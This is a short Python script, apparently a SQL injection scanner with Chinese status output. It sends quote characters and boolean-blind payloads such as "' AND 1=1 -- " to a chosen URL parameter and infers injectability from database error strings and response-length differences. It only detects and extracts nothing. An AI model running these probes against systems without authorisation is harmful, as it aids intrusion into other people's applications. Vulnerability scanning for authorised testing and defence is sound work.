import argparse
import requests

def detect_error_injection(url, param, cookie=None):
    headers = {"User-Agent":"Mozilla/5.0"}
    cookies = {}
    if cookie:
        for item in cookie.split(";"):
            k,v = item.strip().split("=",1)
            cookies[k]=v
    payloads = ["'", "\""]
    error_signs = [
        "you have an error in your sql syntax",
        "MySQL server version",
        "unclosed quotation mark",
        "ORA-01756",
        "syntax error",
        "SQLite"
    ]
    for p in payloads:
        params = {param:p}
        try:
            resp = requests.get(url,params=params,headers=headers,cookies=cookies,timeout=8)
            resp_text = resp.text.lower()
            for sig in error_signs:
                if sig.lower() in resp_text:
                    return True, p
        except Exception as e:
            continue
    return False, None

def detect_boolean_blind(url, param, cookie=None):
    headers = {"User-Agent":"Mozilla/5.0"}
    cookies = {}
    if cookie:
        for item in cookie.split(";"):
            k,v = item.strip().split("=",1)
            cookies[k]=v
    payload_true = "' AND 1=1 -- "
    payload_false = "' AND 1=2 -- "
    try:
        resp1 = requests.get(url,params={param:payload_true},headers=headers,cookies=cookies,timeout=8)
        resp2 = requests.get(url,params={param:payload_false},headers=headers,cookies=cookies,timeout=8)
        len1 = len(resp1.text)
        len2 = len(resp2.text)
        if abs(len1 - len2) > 80:
            return True
    except Exception:
        pass
    return False

def main():
    parser = argparse.ArgumentParser(description="SQLi probe tool")
    parser.add_argument("--url",required=True)
    parser.add_argument("--param",required=True)
    parser.add_argument("--cookie")
    args = parser.parse_args()

    print(f"[*] 目标 {args.url} 参数:{args.param}")
    err_ok, payload = detect_error_injection(args.url, args.param, args.cookie)
    if err_ok:
        print(f"[!] 发现报错注入，payload:{payload}")
    else:
        print("[*] 未检测报错注入")

    bool_ok = detect_boolean_blind(args.url, args.param, args.cookie)
    if bool_ok:
        print("[!] 发现布尔盲注")
    else:
        print("[*] 未检测布尔盲注")

if __name__ == "__main__":
    main()
